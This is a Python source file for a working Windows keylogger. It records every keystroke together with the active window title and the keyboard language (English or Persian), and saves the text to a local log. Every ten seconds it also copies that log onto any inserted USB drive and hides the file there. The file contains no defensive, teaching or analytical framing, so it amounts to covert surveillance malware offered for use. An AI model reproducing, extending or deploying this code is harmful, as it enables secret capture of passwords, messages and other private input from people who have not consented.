from pynput import keyboard
import logging
import win32gui
import win32api
import win32con
import win32file
from threading import Timer
import os
import getpass
import ctypes

# Log file paths
USER_NAME = getpass.getuser()
LOCAL_LOG_PATH = os.path.join(os.path.expanduser("~"), 'Logs', 'keylog.txt')  # C:\Users\<Username>\Logs\keylog.txt
USB_LOG_DIR = 'logs'  # Subdirectory on USB
USB_LOG_FILENAME = 'keylog.txt'  # File name on USB
os.makedirs(os.path.dirname(LOCAL_LOG_PATH), exist_ok=True)

# Configure local logging with UTF-8 encoding
logger = logging.getLogger()
logger.setLevel(logging.DEBUG)
handler = logging.FileHandler(LOCAL_LOG_PATH, encoding='utf-8')
formatter = logging.Formatter("%(asctime)s - Window: %(window)s - %(message)s")
handler.setFormatter(formatter)
logger.addHandler(handler)

# Tracking variables
current_string = ""
modifiers = set()
last_language = None

# Get all USB drive letters
def get_usb_drives():
    try:
        drives = win32api.GetLogicalDriveStrings().split('\0')[:-1]
        usb_drives = [drive for drive in drives if win32file.GetDriveType(drive) == win32file.DRIVE_REMOVABLE]
        return usb_drives if usb_drives else []
    except Exception:
        return []

# Hide file on USB
def hide_file(file_path):
    try:
        win32api.SetFileAttributes(file_path, win32con.FILE_ATTRIBUTE_HIDDEN)
    except Exception as e:
        logger.error(f"Error hiding file: {e}", extra={"window": "Unknown"})

# Get current keyboard language
def get_keyboard_language():
    try:
        klid_buffer = ctypes.create_unicode_buffer(9)
        ctypes.windll.user32.GetKeyboardLayoutNameW(klid_buffer)
        klid = klid_buffer.value
        lang_map = {
            "00000409": "[EN]",  # English (US)
            "00000809": "[EN-GB]",  # English (UK)
            "00000429": "[FA]",  # Persian (Farsi)
            "00050429": "[FA]",  # Persian (Standard)
        }
        return lang_map.get(klid, "")  # Empty string if language not recognized
    except Exception:
        return ""

# Get active window title
def get_active_window():
    try:
        hwnd = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(hwnd)
    except:
        return "Unknown"

# Flush logs to local file and all USB drives (if available)
def flush_log():
    global current_string, last_language
    if current_string:
        window = get_active_window()
        lang = get_keyboard_language()
        log_string = f"{lang} {current_string}".strip()
        logger.info(f"Logged string: {log_string}", extra={"window": window})
        usb_drives = get_usb_drives()
        for usb_drive in usb_drives:
            usb_log_path = os.path.join(usb_drive, USB_LOG_DIR, USB_LOG_FILENAME)
            try:
                os.makedirs(os.path.dirname(usb_log_path), exist_ok=True)
                with open(usb_log_path, 'a', encoding='utf-8') as f:
                    f.write(f"{window} - {log_string}\n")
                hide_file(usb_log_path)
            except Exception as e:
                logger.error(f"Error writing to USB {usb_drive}: {e}", extra={"window": window})
        current_string = ""
        last_language = lang
    Timer(10.0, flush_log).start()

# Handle key press events
def on_press(key):
    global current_string, last_language
    window = get_active_window()
    try:
        lang = get_keyboard_language()
        shift_pressed = keyboard.Key.shift in modifiers or keyboard.Key.shift_r in modifiers
        # Flush on language switch or Shift+Alt combo
        if (lang != last_language and current_string) or (key in [keyboard.Key.alt, keyboard.Key.alt_r, keyboard.Key.alt_gr] and shift_pressed):
            flush_log()
            if lang:
                logger.info(f"Language switched to: {lang}", extra={"window": window})
        if key in [keyboard.Key.shift, keyboard.Key.shift_r, keyboard.Key.ctrl, keyboard.Key.ctrl_r, keyboard.Key.alt, keyboard.Key.alt_r, keyboard.Key.alt_gr]:
            modifiers.add(key)
            special_keys = {
                keyboard.Key.shift: "[SHIFT_L]",
                keyboard.Key.shift_r: "[SHIFT_R]",
                keyboard.Key.ctrl: "[CTRL_L]",
                keyboard.Key.ctrl_r: "[CTRL_R]",
                keyboard.Key.alt: "[ALT_L]",
                keyboard.Key.alt_r: "[ALT_R]",
                keyboard.Key.alt_gr: "[ALT_GR]",
            }
            modifier = special_keys.get(key, f"[UNKNOWN_MOD: {key}]")
            logger.info(f"Modifier pressed: {modifier}", extra={"window": window})
        else:
            char = key.char if hasattr(key, 'char') and key.char else None
            if char:
                current_string += char
            else:
                special_keys = {
                    keyboard.Key.enter: "[ENTER]",
                    keyboard.Key.backspace: "[BACKSPACE]",
                    keyboard.Key.tab: "[TAB]",
                    keyboard.Key.space: " ",
                    keyboard.Key.esc: "[ESC]",
                }
                special = special_keys.get(key, f"[UNKNOWN: {str(key)}]")
                current_string += special
                logger.info(f"Special key: {special}", extra={"window": window})
    except Exception as e:
        logger.error(f"Error on press: {e}", extra={"window": window})

# Handle key release events
def on_release(key):
    if key in modifiers:
        modifiers.remove(key)
    if key == keyboard.Key.esc:
        flush_log()
        return False

# Start flush timer
Timer(10.0, flush_log).start()

# Start keyboard listener
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()